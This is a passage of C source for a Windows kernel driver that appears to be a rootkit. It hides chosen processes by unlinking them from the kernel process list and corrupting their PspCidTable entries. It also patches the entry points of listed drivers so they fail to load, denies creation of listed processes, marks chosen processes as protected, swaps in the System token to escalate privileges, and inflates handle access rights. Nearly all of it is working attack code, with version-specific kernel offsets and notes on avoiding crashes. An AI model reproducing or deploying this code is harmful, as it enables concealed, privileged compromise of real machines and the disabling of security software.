        KM_POLICY* dst = &g_polBufs[(cur ^ 1) & 1];
        *dst = *tmp;
        InterlockedExchange(&g_polActive, cur ^ 1);
    }
    InterlockedIncrement(&g_reloads);
    InterlockedIncrement(&g_tick);
    ExFreePoolWithTag(tmp, 'kmtp');
}

/* PspCidTable hiding */

static BOOLEAN KmIsKernelPtr(PVOID p);

static ULONG64 KmCidDecode(ULONG64 lo)
{
    /* _HANDLE_TABLE_ENTRY.ObjectPointerBits : 44 bits at bit 20 */
    return ((lo >> 20) << 4) | 0xFFFF000000000000ULL;
}

/* ExpLookupHandleTableEntry, x64: handle index = id >> 2, 8 index bits per
   level, 16-byte entries.  Validated by decoding handle 4 and comparing it
   with PsInitialSystemProcess. */
static volatile ULONG g_cidScheme = 0;   /* 0 = low-bits-first, 1 = high-bits-first */

static PUCHAR KmCidEntryEx(PVOID table, ULONG id, ULONG scheme)
{
    if (!table || !MmIsAddressValid(table) || !MmIsAddressValid((PUCHAR)table + 0xF)) return NULL;
    ULONG_PTR code = *(volatile ULONG_PTR*)((PUCHAR)table + 8);   /* _HANDLE_TABLE.TableCode */
    ULONG lvl = (ULONG)(code & 3);
    PUCHAR base = (PUCHAR)(code & ~(ULONG_PTR)3);
    ULONG idx = id >> 2;
    if (lvl > 2) return NULL;
    if (scheme == 0) {
        while (lvl > 0) {
            if (!base || !MmIsAddressValid(base)) return NULL;
            ULONG_PTR slot = (ULONG_PTR)base + ((idx & 0xFF) << 3);
            if (!MmIsAddressValid((PVOID)slot)) return NULL;
            base = (PUCHAR)(*(PVOID*)slot);
            idx >>= 8;
            lvl--;
        }
    } else {
        ULONG lv = lvl;
        while (lv > 0) {
            ULONG sh = 8 * lv;            /* L=1: idx>>8 ; L=2: idx>>16 then >>8 */
            lv--;
            if (!base || !MmIsAddressValid(base)) return NULL;
            ULONG_PTR slot = (ULONG_PTR)base + (((idx >> sh) & 0xFF) << 3);
            if (!MmIsAddressValid((PVOID)slot)) return NULL;
            base = (PUCHAR)(*(PVOID*)slot);
        }
        idx &= 0xFF;
    }
    if (!base || !MmIsAddressValid(base)) return NULL;
    ULONG_PTR e = (ULONG_PTR)base + ((ULONG_PTR)idx << 4);
    if (!MmIsAddressValid((PVOID)e)) return NULL;
    return (PUCHAR)e;
}

static PUCHAR KmCidEntry(PVOID table, ULONG id)
{
    return KmCidEntryEx(table, id, g_cidScheme);
}

static PVOID KmFindCidTable(VOID)
{
    KmTrace(0x203);
    PLIST_ENTRY head = KmLoadedModuleHead();
    if (!head) { g_cidNoHead = 1; KmTrace(0x204); return NULL; }
    PLIST_ENTRY cur = head->Flink;
    for (ULONG tries = 0; tries < 4 && cur && cur != head; tries++, cur = cur->Flink) {
        PKLDR_ENTRY me = (PKLDR_ENTRY)cur;
        PUCHAR base = (PUCHAR)me->DllBase;
        ULONG size = me->SizeOfImage;
        if (tries == 0) { g_cidScanBase = (ULONG64)(ULONG_PTR)base; g_cidSizes[0] = size; }
        if (tries < 4) g_cidSizes[tries] = size;
        if (!base || size < 0x100000 || size > 0x8000000) continue;
        g_cidMods++;
        for (ULONG_PTR off = 0; off + 8 < (ULONG_PTR)size; off += 8) {
            ULONG_PTR q = *(ULONG_PTR*)(base + off);
            if ((q & 0xFFFF000000000000ULL) != 0xFFFF000000000000ULL) continue;
            if ((q & 3) == 3) continue;
            PVOID tbl = (PVOID)(q & ~(ULONG_PTR)3);
            if (!MmIsAddressValid(tbl) || !MmIsAddressValid((PUCHAR)tbl + 0xF)) continue;
            g_cidCand++;
            { ULONG lv0 = (ULONG)(*(ULONG_PTR*)((PUCHAR)tbl + 8) & 3); if (lv0 < 4) g_cidLvlCnt[lv0]++; }
            for (ULONG sch = 0; sch < 2; sch++) {
                PUCHAR e = KmCidEntryEx(tbl, 4, sch);
                if (!e) continue;
                g_cidEntry++;
                ULONG64 lo = *(volatile ULONG64*)e;
                g_cidDec++;
                ULONG64 exp = (ULONG64)(ULONG_PTR)PsInitialSystemProcess;
                g_cidLastExp = exp;
                if ((lo >> 20) == 0) { g_cidLastDec = KmCidDecode(lo); continue; }
                g_cidDecNZ++;
                if (g_cidNZN < 8 && lo > 0x10000000ULL) g_cidNZ[g_cidNZN++] = lo;
                ULONG64 var[4];
                var[0] = ((lo >> 20) << 4) | 0xFFFF000000000000ULL;
                var[1] = ((lo >> 16) << 4) | 0xFFFF000000000000ULL;
                var[2] = ((lo >> 24) << 4) | 0xFFFF000000000000ULL;
                var[3] = lo;
                g_cidLastDec = var[0];
                if (var[0] == exp) {
                    g_cidScheme = sch; g_cidVar = 0;
                    DbgPrint("[WCRK-KM] PspCidTable @ %p code=0x%llX level=%lu scheme=%lu\n", tbl,
                             (unsigned long long)(*(ULONG_PTR*)((PUCHAR)tbl + 8)),
                             (ULONG)(*(ULONG_PTR*)((PUCHAR)tbl + 8) & 3), g_cidScheme);
                    return tbl;
                }
            }
        }
    }
    KmTrace(0x205);
    return NULL;
}

/* Get a benign, long-lived kernel object to park in hidden CID slots.
   Kernel lookups (PsLookupProcessByProcessId / PsLookupThreadByThreadId)
   dereference the decoded pointer unconditionally; a NULL slot pointer
   faults (bugcheck 0x3B / 0x50).  Pointing the slot at a non-process
   object makes the type check fail cleanly: it returns STATUS_INVALID_CID
   instead of crashing. */
static VOID KmCidEnsureDecoy(VOID)
{
    if (g_cidDecoy) return;
    if (!g_cidDecoyH) {
        OBJECT_ATTRIBUTES oa;
        InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
        NTSTATUS st = ZwCreateEvent(&g_cidDecoyH, EVENT_ALL_ACCESS, &oa, NotificationEvent, FALSE);
        if (!NT_SUCCESS(st)) { g_cidDecoyH = NULL; DbgPrint("[WCRK-KM] decoy create failed 0x%lx\n", st); return; }
    }
    PVOID obj = NULL;
    if (NT_SUCCESS(ObReferenceObjectByHandle(g_cidDecoyH, 0, NULL, KernelMode, &obj, NULL))) {
        g_cidDecoy = obj;
        DbgPrint("[WCRK-KM] cid decoy @ %p\n", obj);
    }
}

static VOID KmCidClear(ULONG_PTR entry, ULONG pid, ULONG kind)
{
    volatile ULONG64* q = (volatile ULONG64*)entry;
    ULONG64 lo = *q;
    ULONG64 saved = lo;
    if ((lo >> 20) == 0) return;            /* already an empty slot */
    if (g_cidSaveN >= ARRAYSIZE(g_cidSave)) return;
    g_cidSave[g_cidSaveN].entry = entry;
    g_cidSave[g_cidSaveN].lo = lo;
    g_cidSave[g_cidSaveN].pid = pid;
    g_cidSave[g_cidSaveN].kind = kind;
    g_cidSaveN++;
    ULONG64 newlo = lo & 0xFFFFF;
    if (g_cidDecoy) {
        ULONG64 bits = (((ULONG64)(ULONG_PTR)g_cidDecoy >> 4) << 20);
        newlo |= bits;
    }
    *q = newlo;
    (void)saved;
}

static VOID KmCidRestorePid(ULONG pid)
{
    for (ULONG i = 0; i < g_cidSaveN; ) {
        if (g_cidSave[i].pid == pid) {
            if (g_cidSave[i].entry && MmIsAddressValid((PVOID)g_cidSave[i].entry))
                *(volatile ULONG64*)g_cidSave[i].entry = g_cidSave[i].lo;
            g_cidSave[i] = g_cidSave[--g_cidSaveN];
        } else i++;
    }
}

static VOID KmCidRestoreAll(VOID)
{
    for (ULONG i = 0; i < g_cidSaveN; i++) {
        if (g_cidSave[i].entry && MmIsAddressValid((PVOID)g_cidSave[i].entry))
            *(volatile ULONG64*)g_cidSave[i].entry = g_cidSave[i].lo;
    }
    g_cidSaveN = 0;
}

/* Clear the process CID entry and every thread entry owned by that process. */
static VOID KmCidHideFor(PEPROCESS proc, ULONG pid)
{
    KmTrace(0x201);
    if (!g_cidTable) {
        if (!g_cidTried) { g_cidTried = TRUE; g_cidTable = KmFindCidTable(); }
        if (!g_cidTable) { KmTrace(0x202); return; }
    }
    KmTrace(0x210);
    KmCidEnsureDecoy();
    __try {
        PUCHAR e = KmCidEntry(g_cidTable, pid);
        if (e) KmCidClear((ULONG_PTR)e, pid, 0);
    } __except (1) { g_cidErr = 0xE2; KmTrace(0x2E2); }

    ULONG_PTR code = *(volatile ULONG_PTR*)((PUCHAR)g_cidTable + 8);
    ULONG lvl = (ULONG)(code & 3);
    if (lvl > 1) { g_cidErr = 0xE1; KmTrace(0x2E1); return; }
    ULONG maxId = (lvl == 0) ? 0x400 : 0x40000;
    ULONG hid = 0;
    for (ULONG id = 4; id < maxId; id += 4) {
        if (id == pid) continue;
        __try {
            PUCHAR te = KmCidEntry(g_cidTable, id);
            if (te) {
                ULONG64 lo = *(volatile ULONG64*)te;
                if ((lo >> 20) != 0) {
                    PVOID obj = (PVOID)(ULONG_PTR)KmCidDecode(lo);
                    if (KmIsKernelPtr(obj) && MmIsAddressValid(obj) && MmIsAddressValid((PUCHAR)obj + 0x40)) {
                        if (ObGetObjectType(obj) == *PsThreadType && PsGetThreadProcess((PETHREAD)obj) == proc) {
                            KmCidClear((ULONG_PTR)te, pid, 1);
                            hid++;
                        }
                    }
                }
            }
        } __except (1) { g_cidErr = 0xE3; }
    }
    g_cidThHid += hid;
    KmTrace(0x212);
    DbgPrint("[WCRK-KM] cid hide pid %lu: threads=%lu saves=%lu err=0x%lx\n", pid, hid, g_cidSaveN, g_cidErr);
}

/* process hide */

static PLIST_ENTRY KmApLinks(PEPROCESS p)
{
    return (PLIST_ENTRY)((PUCHAR)p + g_apLinksOff);
}

static BOOLEAN KmIsKernelPtr(PVOID p)
{
    return ((ULONG_PTR)p >= 0xFFFF800000000000ULL) && (((ULONG_PTR)p & 7) == 0);
}

static BOOLEAN KmValidateOffset(ULONG off)
{
    if (!PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return FALSE;
    PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + off);
    if (!MmIsAddressValid(head)) return FALSE;
    if (!KmIsKernelPtr(head->Flink) || !MmIsAddressValid(head->Flink)) return FALSE;
    if (head->Flink->Blink != head) return FALSE;
    ULONG good = 0;
    PLIST_ENTRY cur = head->Flink;
    for (ULONG n = 0; n < 600 && cur != head; n++) {
        if (!KmIsKernelPtr(cur) || !MmIsAddressValid(cur)) return FALSE;
        PEPROCESS p = (PEPROCESS)((PUCHAR)cur - off);
        if (!MmIsAddressValid(p)) return FALSE;
        PCHAR nm = PsGetProcessImageFileName(p);
        if (nm && MmIsAddressValid(nm) && nm[0] >= 0x20 && nm[0] < 0x7f) good++;
        if (!KmIsKernelPtr(cur->Flink)) return FALSE;
        cur = cur->Flink;
    }
    return (cur == head && good >= 20);
}

static BOOLEAN KmFindApLinksOffset(VOID)
{
    if (g_apLinksOff) return TRUE;
    if (!PsInitialSystemProcess) return FALSE;
    if (!MmIsAddressValid(PsInitialSystemProcess)) return FALSE;

    /* Prefer the known EPROCESS.ActiveProcessLinks offset for the running
       build; other EPROCESS list fields (0x110, 0x418, 0x540 ...) also walk
       as plausible process chains, so a blind scan picks the wrong one. */
    RTL_OSVERSIONINFOW vi;
    ULONG build = 0;
    RtlZeroMemory(&vi, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (NT_SUCCESS(RtlGetVersion(&vi))) build = vi.dwBuildNumber;

    ULONG table[6];
    int n = 0;
    if (build >= 26100) table[n++] = 0x1d8;   /* Win11 24H2+ : UniqueProcessId 0x1d0 */
    table[n++] = 0x448;                        /* Win10 20H1 .. Win11 23H2 */
    table[n++] = 0x2f0;                        /* Win10 1507/1607 */
    table[n++] = 0x1e0;
    for (int i = 0; i < n; i++) {
        if (KmValidateOffset(table[i])) {
            g_apLinksOff = table[i];
            DbgPrint("[WCRK-KM] ActiveProcessLinks = 0x%X (build %lu, table)\n", g_apLinksOff, build);
            return TRUE;
        }
    }
    for (ULONG off = 0x100; off < 0xa00; off += 8) {
        if (KmValidateOffset(off)) {
            g_apLinksOff = off;
            DbgPrint("[WCRK-KM] ActiveProcessLinks = 0x%X (build %lu, scan)\n", off, build);
            return TRUE;
        }
    }
    return FALSE;
}

static ULONG KmScanCandidates(KM_DUMP* d)
{
    ULONG cnt = 0;
    if (!PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return 0;
    for (ULONG off = 0x100; off < 0xa00; off += 8) {
        PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + off);
        if (!MmIsAddressValid(head)) break;
        if (!KmIsKernelPtr(head->Flink) || !MmIsAddressValid(head->Flink)) continue;
        if (head->Flink->Blink != head) continue;
        ULONG good = 0, bad = 0;
        PLIST_ENTRY cur = head->Flink;
        for (ULONG n = 0; n < 500 && cur != head; n++) {
            if (!KmIsKernelPtr(cur) || !MmIsAddressValid(cur)) { bad++; break; }
            PEPROCESS p = (PEPROCESS)((PUCHAR)cur - off);
            if (!MmIsAddressValid(p)) { bad++; break; }
            HANDLE pid = PsGetProcessId(p);
            if ((ULONG_PTR)pid >= 0x200000) { bad++; break; }
            PCHAR nm = PsGetProcessImageFileName(p);
            if (nm && MmIsAddressValid(nm) && nm[0] >= 0x20 && nm[0] < 0x7f) good++;
            if (!KmIsKernelPtr(cur->Flink)) { bad++; break; }
            cur = cur->Flink;
        }
        if (bad == 0 && good >= 20) {
            if (cnt < 48) { d->candOff[cnt] = off; d->candCounts[cnt] = good; cnt++; }
        }
    }
    return cnt;
}

static BOOLEAN KmImageMatches(PEPROCESS p, const KM_LIST* list)
{
    PCHAR nm = PsGetProcessImageFileName(p);
    if (!nm) return FALSE;
    WCHAR wname[32];
    ULONG i = 0;
    for (; i < 15 && nm[i]; i++) wname[i] = (WCHAR)(UCHAR)nm[i];
    wname[i] = 0;
    return KmListMatch(list, wname);
}

static VOID KmHideProc(PEPROCESS p)
{
    if (!p || g_hiddenCount >= KM_MAX_PROC) return;
    PLIST_ENTRY e = KmApLinks(p);
    for (ULONG i = 0; i < g_hiddenCount; i++) {
        if (g_hidden[i].proc == p) return;
    }
    if (!KmIsKernelPtr(e->Flink) || !KmIsKernelPtr(e->Blink)) return;
    /* Do NOT self-loop the node: a concurrent list walker that already holds
       a pointer to it would spin forever.  Leave the stale links in place;
       g_hidden[] is what prevents a second unlink. */
    e->Blink->Flink = e->Flink;
    e->Flink->Blink = e->Blink;
    g_hidden[g_hiddenCount].proc = p;
    g_hidden[g_hiddenCount].links = e;
    g_hidden[g_hiddenCount].pid = (ULONG)(ULONG_PTR)PsGetProcessId(p);
    g_hiddenCount++;
    if (g_polLoaded && KPOL->cid) KmCidHideFor(p, (ULONG)(ULONG_PTR)PsGetProcessId(p));
}

static VOID KmUnhideAll(VOID)
{
    KmCidRestoreAll();
    if (!g_apLinksOff) { g_hiddenCount = 0; return; }
    for (ULONG i = 0; i < g_hiddenCount; i++) {
        KM_HIDDEN_PROC* h = &g_hidden[i];
        /* Process may have exited while hidden: validate pointer still live */
        PEPROCESS probe = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)h->pid, &probe))) continue;
        if (probe != h->proc) { ObDereferenceObject(probe); continue; }
        PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
        if (KmIsKernelPtr(head->Flink) && KmIsKernelPtr(head->Blink)) {
            PLIST_ENTRY e = h->links;
            e->Flink = head;
            e->Blink = head->Blink;
            head->Blink->Flink = e;
            head->Blink = e;
        }
        ObDereferenceObject(probe);
    }
    g_hiddenCount = 0;
}

/* blocking */

/* write through a read-only image page: lock it in an MDL, map it writable */
static BOOLEAN KmWriteImageBytes(PVOID dst, const VOID* src, SIZE_T len)
{
    PMDL mdl = IoAllocateMdl(dst, (ULONG)len, FALSE, FALSE, NULL);
    if (!mdl) return FALSE;
    BOOLEAN locked = FALSE, ok = FALSE;
    __try {
        MmProbeAndLockPages(mdl, KernelMode, IoModifyAccess);
        locked = TRUE;
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
    if (locked) {
        PVOID map = MmMapLockedPagesSpecifyCache(mdl, KernelMode, MmCached, NULL, FALSE,
                                                 HighPagePriority | MdlMappingNoExecute);
        if (map) {
            memcpy(map, src, len);
            MmUnmapLockedPages(map, mdl);
            ok = TRUE;
        }
        MmUnlockPages(mdl);
    }
    IoFreeMdl(mdl);
    return ok;
}

/* Load-image notify (kernel images only, pid == 0): a listed image gets its
   entry point overwritten with "mov eax, STATUS_ACCESS_DENIED ; ret" before
   DriverEntry runs, so sc start fails and the driver never initialises. */
static VOID KmLoadImageNotify(PUNICODE_STRING fullName, HANDLE pid, PIMAGE_INFO img)
{
    if (pid != NULL) return;
    if (!img || !img->ImageBase || !fullName) return;
    if (!g_polLoaded || !KPOL->enabled || KPOL->blockImages.count == 0) return;
    WCHAR name[KM_MAX_CCH];
    if (!KmCopyUni(fullName, name, KM_MAX_CCH)) return;
    if (!KmSuffixMatch(&KPOL->blockImages, name)) return;
    UCHAR stub[6] = { 0xB8, 0x22, 0x00, 0x00, 0xC0, 0xC3 };
    __try {
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)img->ImageBase;
        if (dos->e_magic == IMAGE_DOS_SIGNATURE) {
            PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((ULONG_PTR)img->ImageBase + dos->e_lfanew);
            PVOID ep = (PVOID)((ULONG_PTR)img->ImageBase + nt->OptionalHeader.AddressOfEntryPoint);
            if (KmWriteImageBytes(ep, stub, sizeof(stub))) {
                InterlockedIncrement(&g_blkImages);
                DbgPrint("[WCRK-KM] blocked image load: %ws\n", name);
            }
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
}

/* On process exit the kernel removes the CID entry and unlinks the process
   node itself; both were tampered with, so put them back before it runs. */
static VOID KmProcNotify(PEPROCESS proc, HANDLE pid, PPS_CREATE_NOTIFY_INFO info)
{
    if (info) {
        if (g_polLoaded && KPOL->enabled && KPOL->blockProcs.count && info->ImageFileName) {
            WCHAR name[KM_MAX_CCH];
            if (KmCopyUni(info->ImageFileName, name, KM_MAX_CCH) && KmSuffixMatch(&KPOL->blockProcs, name)) {
                if (info->CreationStatus == STATUS_SUCCESS || NT_SUCCESS(info->CreationStatus))
                    info->CreationStatus = STATUS_ACCESS_DENIED;
                InterlockedIncrement(&g_blkProcs);
                DbgPrint("[WCRK-KM] blocked process creation: %ws\n", name);
            }
        }
        return;
    }
    ULONG p = (ULONG)(ULONG_PTR)pid;
    for (ULONG i = 0; i < g_hiddenCount; i++) {
        if (g_hidden[i].pid != p && g_hidden[i].proc != proc) continue;
        KmCidRestorePid(p);
        PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
        if (KmIsKernelPtr(head->Flink) && KmIsKernelPtr(head->Blink)) {
            PLIST_ENTRY e = g_hidden[i].links;
            e->Flink = head;
            e->Blink = head->Blink;
            head->Blink->Flink = e;
            head->Blink = e;
        }
        g_hidden[i] = g_hidden[--g_hiddenCount];
        DbgPrint("[WCRK-KM] hidden pid %lu exited: cid restored, relinked\n", p);
        break;
    }
    for (ULONG k = 0; k < g_pplN; k++) {
        if (g_ppl[k].pid != p && g_ppl[k].proc != proc) continue;
        g_ppl[k] = g_ppl[--g_pplN];
        DbgPrint("[WCRK-KM] ppl pid %lu exited\n", p);
        break;
    }
    for (ULONG k = 0; k < g_tokN; k++) {
        if (g_tok[k].pid != p && g_tok[k].proc != proc) continue;
        g_tok[k] = g_tok[--g_tokN];
        DbgPrint("[WCRK-KM] tok pid %lu exited\n", p);
        break;
    }
}

typedef struct _KM_PENDING { ULONG pid; LONG tick; } KM_PENDING;
static KM_PENDING g_pending[64];
static ULONG g_pendingN = 0;

static VOID KmApplyProcHiding(VOID)
{
    if (!g_polLoaded) return;
    if (!KPOL->enabled || !KPOL->dkom) {
        if (g_hiddenCount) KmUnhideAll();
        g_pendingN = 0;
        return;
    }
    if (!KmFindApLinksOffset()) return;
    if (!PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return;

    KM_PENDING np[64];
    ULONG npN = 0;

    KeEnterCriticalRegion();
    PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
    PLIST_ENTRY cur = head->Flink;
    ULONG guard = 0;
    while (cur && cur != head && guard++ < 4096) {
        if (!KmIsKernelPtr(cur)) break;
        PEPROCESS proc = (PEPROCESS)((PUCHAR)cur - g_apLinksOff);
        PLIST_ENTRY next = cur->Flink;
        if (!MmIsAddressValid(proc)) break;
        if (KmImageMatches(proc, &KPOL->images) && proc != PsInitialSystemProcess) {
            ULONG pid = (ULONG)(ULONG_PTR)PsGetProcessId(proc);
            LONG firstTick = -1;
            for (ULONG i = 0; i < g_pendingN; i++) {
                if (g_pending[i].pid == pid) { firstTick = g_pending[i].tick; break; }
            }
            if (firstTick < 0) {
                /* never unlink a process that was just created: the kernel's
                   NtCreateUserProcess path still walks ActiveProcessLinks for
                   a short while and the creator hangs if the node is gone. */
                if (npN < 64) { np[npN].pid = pid; np[npN].tick = g_tick; npN++; }
            } else if ((LONG)(g_tick - firstTick) >= 4) {
                DbgPrint("[WCRK-KM] hiding pid %lu\n", pid);
                KmHideProc(proc);
            } else {
                if (npN < 64) { np[npN].pid = pid; np[npN].tick = firstTick; npN++; }
            }
        }
        cur = next;
    }
    KeLeaveCriticalRegion();

    g_pendingN = npN;
    for (ULONG i = 0; i < npN; i++) g_pending[i] = np[i];
}


/* process protection */

static VOID KmInitProtOffsets(VOID)
{
    RTL_OSVERSIONINFOW v;
    RtlZeroMemory(&v, sizeof(v));
    v.dwOSVersionInfoSize = sizeof(v);
    if (!NT_SUCCESS(RtlGetVersion(&v))) return;
    if (v.dwMajorVersion == 10 && v.dwBuildNumber >= 26100) {
        g_sigOff = 0x5F8; g_secOff = 0x5F9; g_protOff = 0x5FA;
    } else if (v.dwMajorVersion == 10 && v.dwBuildNumber >= 19041) {
        g_sigOff = 0x878; g_secOff = 0x879; g_protOff = 0x87A;
    }
    if (v.dwMajorVersion == 10 && v.dwBuildNumber >= 26100) g_tokOff = 0x248;
    else if (v.dwMajorVersion == 10 && v.dwBuildNumber >= 19041) g_tokOff = 0x4B8;
    /* ObjectTable is only wired for the build family we verified:
       0x300 on 26100/26200/26300. Other builds keep elevating off. */
    if (v.dwMajorVersion == 10 && v.dwBuildNumber >= 26100) g_objTableOff = 0x300;
}

static VOID KmRestoreProtection(VOID)
{
    if (!g_protOff) return;
    for (ULONG i = 0; i < g_pplN; i++) {
        KM_PPL* e = &g_ppl[i];
        if (!e->proc || !MmIsAddressValid(e->proc)) continue;
        if ((ULONG)(ULONG_PTR)PsGetProcessId(e->proc) != e->pid) continue;
        *(UCHAR*)((PUCHAR)e->proc + g_sigOff) = e->oldSig;
        *(UCHAR*)((PUCHAR)e->proc + g_secOff) = e->oldSec;
        *(UCHAR*)((PUCHAR)e->proc + g_protOff) = e->oldProt;
    }
    g_pplN = 0;
}

/* mark matching processes as protected: _PS_PROTECTION at +Protection,
   optional SignatureLevel / SectionSignatureLevel bytes; restored on State=0,
   on unload and when the process exits (pid removed in the exit notify) */
static VOID KmApplyProtection(VOID)
{
    if (!g_protOff) return;
    if (!g_polLoaded || !KPOL->enabled || !KPOL->protectLevel || KPOL->protectImages.count == 0) {
        if (g_pplN) KmRestoreProtection();
        return;
    }
    if (!g_apLinksOff) return;
    if (!PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return;

    KeEnterCriticalRegion();
    PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
    PLIST_ENTRY cur = head->Flink;
    ULONG guard = 0;
    while (cur && cur != head && guard++ < 4096) {
        if (!KmIsKernelPtr(cur)) break;
        PEPROCESS proc = (PEPROCESS)((PUCHAR)cur - g_apLinksOff);
        PLIST_ENTRY next = cur->Flink;
        if (!MmIsAddressValid(proc)) break;
        if (KmImageMatches(proc, &KPOL->protectImages)) {
            BOOLEAN known = FALSE;
            for (ULONG i = 0; i < g_pplN; i++) if (g_ppl[i].proc == proc) { known = TRUE; break; }
            if (!known && g_pplN < KM_MAX_PPL) {
                UCHAR* pp = (UCHAR*)proc + g_protOff;
                if (*pp == 0) {
                    KM_PPL* e = &g_ppl[g_pplN];
                    e->proc = proc;
                    e->pid = (ULONG)(ULONG_PTR)PsGetProcessId(proc);
                    e->oldSig = *(UCHAR*)((PUCHAR)proc + g_sigOff);
                    e->oldSec = *(UCHAR*)((PUCHAR)proc + g_secOff);
                    e->oldProt = *pp;
                    if (KPOL->protectSig) *(UCHAR*)((PUCHAR)proc + g_sigOff) = (UCHAR)KPOL->protectSig;
                    if (KPOL->protectSec) *(UCHAR*)((PUCHAR)proc + g_secOff) = (UCHAR)KPOL->protectSec;
                    *pp = (UCHAR)KPOL->protectLevel;
                    g_pplN++;
                    InterlockedIncrement(&g_pplApplied);
                    DbgPrint("[WCRK-KM] ppl pid=%lu prot=0x%02X sig=%u sec=%u\n",
                            e->pid, (ULONG)KPOL->protectLevel, KPOL->protectSig, KPOL->protectSec);
                }
            }
        }
        cur = next;
    }
    KeLeaveCriticalRegion();
}

/* token steal */

/* swap the target's primary-token pointer with the System token. The reference
   taken with PsReferencePrimaryToken IS the one the EPROCESS field then holds
   (transferred on swap, released on restore with PsDereferencePrimaryToken).
   The old field value is saved raw (EX_FAST_REF, low bits included) and written
   back on restore; its reference is left to the kernel (no double deref). */
static VOID KmStealOne(PEPROCESS proc)
{
    if (!proc || proc == PsInitialSystemProcess) return;
    ULONG pid = (ULONG)(ULONG_PTR)PsGetProcessId(proc);
    if (pid == 0 || pid == 4) return;
    for (ULONG i = 0; i < g_tokN; i++) if (g_tok[i].proc == proc) return;
    if (g_tokN >= KM_MAX_TOK) return;
    PACCESS_TOKEN src = PsReferencePrimaryToken(PsInitialSystemProcess);
    if (!src) return;
    PVOID* field = (PVOID*)((PUCHAR)proc + g_tokOff);
    PVOID old = *field;
    if (((ULONG_PTR)old & ~(ULONG_PTR)0xF) == ((ULONG_PTR)src & ~(ULONG_PTR)0xF)) {
        PsDereferencePrimaryToken(src);            /* already on the System token */
        return;
    }
    KM_TOK* k = &g_tok[g_tokN];
    k->proc = proc; k->pid = pid; k->oldVal = old; k->newTok = (PVOID)src;
    *field = (PVOID)src;
    g_tokN++;
    InterlockedIncrement(&g_tokApplied);
    DbgPrint("[WCRK-KM] token steal pid=%lu old=%p new=%p\n", pid, old, (PVOID)src);
}

static VOID KmRestoreTokenSteal(VOID)
{
    if (!g_tokOff) return;
    for (ULONG i = 0; i < g_tokN; i++) {
        KM_TOK* k = &g_tok[i];
        if (k->proc && MmIsAddressValid(k->proc) && (ULONG)(ULONG_PTR)PsGetProcessId(k->proc) == k->pid) {
            *(PVOID*)((PUCHAR)k->proc + g_tokOff) = k->oldVal;
            if (k->newTok) PsDereferencePrimaryToken((PACCESS_TOKEN)k->newTok);
        }
    }
    g_tokN = 0;
}

static VOID KmApplyTokenSteal(VOID)
{
    if (!g_tokOff) return;
    if (!g_polLoaded || !KPOL->enabled || (KPOL->stealImages.count == 0 && !KPOL->stealPid)) {
        if (g_tokN) KmRestoreTokenSteal();
        return;
    }
    if (KPOL->stealPid) {
        PEPROCESS p = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)KPOL->stealPid, &p))) {
            KmStealOne(p);
            ObDereferenceObject(p);
        }
        return;
    }
    if (!g_apLinksOff || !PsInitialSystemProcess || !MmIsAddressValid(PsInitialSystemProcess)) return;
    KeEnterCriticalRegion();
    PLIST_ENTRY head = KmApLinks(PsInitialSystemProcess);
    PLIST_ENTRY cur = head->Flink;
    ULONG guard = 0;
    while (cur && cur != head && guard++ < 4096) {
        if (!KmIsKernelPtr(cur)) break;
        PEPROCESS proc = (PEPROCESS)((PUCHAR)cur - g_apLinksOff);
        PLIST_ENTRY next = cur->Flink;
        if (!MmIsAddressValid(proc)) break;
        if (KmImageMatches(proc, &KPOL->stealImages)) KmStealOne(proc);
        cur = next;
    }
    KeLeaveCriticalRegion();
}

/* handle elevation */

/* GrantedAccess of a handle in the target's own handle table (nt!ExpLookupHandleTableEntry
   decoding: TableCode at _HANDLE_TABLE+0x8, low 2 bits = level) */
static VOID KmApplyElevate(VOID)
{
    if (!g_polLoaded || !KPOL->enabled || !KPOL->elevPid || !KPOL->elevHandle || !g_objTableOff) return;
    ULONG pid = KPOL->elevPid;
    ULONG hval = KPOL->elevHandle & ~3u;
    ULONG mask = KPOL->elevMask ? (KPOL->elevMask & 0x1FFFFFFF) : 0x1FFFFFFF;
    if (!hval || hval > 0xFFFFF) return;
    if (pid == g_elevLastPid && hval == g_elevLastHandle) return;
    PEPROCESS proc = NULL;
    if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) return;
    ULONG_PTR ot = *(ULONG_PTR*)((PUCHAR)proc + g_objTableOff);
    if (ot && MmIsAddressValid((PVOID)ot)) {
        ULONG_PTR entries = *(ULONG_PTR*)(ot + 8);   /* _HANDLE_TABLE.TableCode */
        if (entries) {
            ULONG level = (ULONG)(entries & 3);
            ULONG_PTR entryAddr = 0;
            if (level == 0) {
                entryAddr = entries + ((ULONG_PTR)hval << 2);
            } else if (level == 1) {
                ULONG_PTR base = *(ULONG_PTR*)(entries + (((ULONG_PTR)hval >> 10) << 3) - 1);
                entryAddr = base + (((ULONG_PTR)hval & 0x3FF) << 2);
            } else {
                ULONG_PTR sub = *(ULONG_PTR*)(entries + (((ULONG_PTR)hval >> 19) << 3) - 2);
                ULONG_PTR base = *(ULONG_PTR*)(sub + ((((ULONG_PTR)hval >> 10) & 0x1FF) << 3));
                entryAddr = base + (((ULONG_PTR)hval & 0x3FF) << 2);
            }
            if (entryAddr && MmIsAddressValid((PVOID)entryAddr)) {
                PULONG ga = (PULONG)(entryAddr + 8);   /* _HANDLE_TABLE_ENTRY.GrantedAccess */
                ULONG old = *ga;
                if (old) {
